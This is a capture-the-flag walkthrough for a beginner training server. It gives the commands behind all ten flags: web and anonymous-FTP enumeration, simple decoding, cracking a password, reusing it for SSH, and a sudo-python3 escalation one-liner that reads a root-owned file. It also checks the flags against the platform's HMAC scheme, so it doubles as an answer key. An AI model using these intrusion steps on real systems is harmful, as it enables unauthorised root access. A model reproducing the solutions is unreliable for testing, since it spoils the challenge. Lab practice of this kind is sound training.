# Orientation Server — live-platform walkthrough

No bugs found — all 10 flags confirmed end to end against a real
orchestrator-provisioned instance (team_secret example below; a real
team gets different values, same HMAC scheme, same commands).

```
docker build -t ctf-boxes/noob-orientation-server:latest -f docker/Dockerfile .
# orchestrator provisions: web (80), ssh (22), ftp (21) + passive range
```

**Flag 1** — HTML comment on the landing page:
```
curl http://<host>:<web_port>/
```

**Flag 2** — `robots.txt` discloses `/welcome/`:
```
curl http://<host>:<web_port>/robots.txt
curl http://<host>:<web_port>/welcome/
```

**Flag 3** — anonymous FTP:
```
curl -u anonymous:anon ftp://<host>:<ftp_port>/flag3.txt
```

**Flag 4** — base64 in `files/notes.txt`:
```
curl http://<host>:<web_port>/files/notes.txt   # decode the base64 blob
```

**Flag 5** — ROT13 in `files/cipher.txt`:
```
curl http://<host>:<web_port>/files/cipher.txt   # rot13 decode
```

**Flag 6** — password-protected zip, PIN from `files/badge-memo.txt` (1973):
```
curl http://<host>:<web_port>/files/secrets.zip -o secrets.zip
unzip -P 1973 secrets.zip
```

**Flag 7** — crack an MD5 from `files/password_audit.txt` (`superman1`,
in any common wordlist), then decrypt `files/handoff.enc`:
```
curl http://<host>:<web_port>/files/password_audit.txt
curl http://<host>:<web_port>/files/handoff.enc -o handoff.enc
openssl enc -d -aes-256-cbc -pbkdf2 -salt -k superman1 -in handoff.enc
```

**Flags 8-10** — SSH as `jmiller`/`superman1` (the cracked password is
also the real Linux password), then a GTFOBins sudo misconfig to root:
```
ssh jmiller@<host> -p <ssh_port>   # password: superman1
cat flag8.txt
cat .config/.flag9
sudo -l   # (root) NOPASSWD: /usr/bin/python3
sudo python3 -c 'import os; os.system("cat /root/flag10.txt")'
```

All 10 values cross-checked directly against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` wrapped
`HLC{...}` — exact match for every flag, confirming this derives the
identical value `ctf-platform/app/flags.py:expected_flag()` computes.
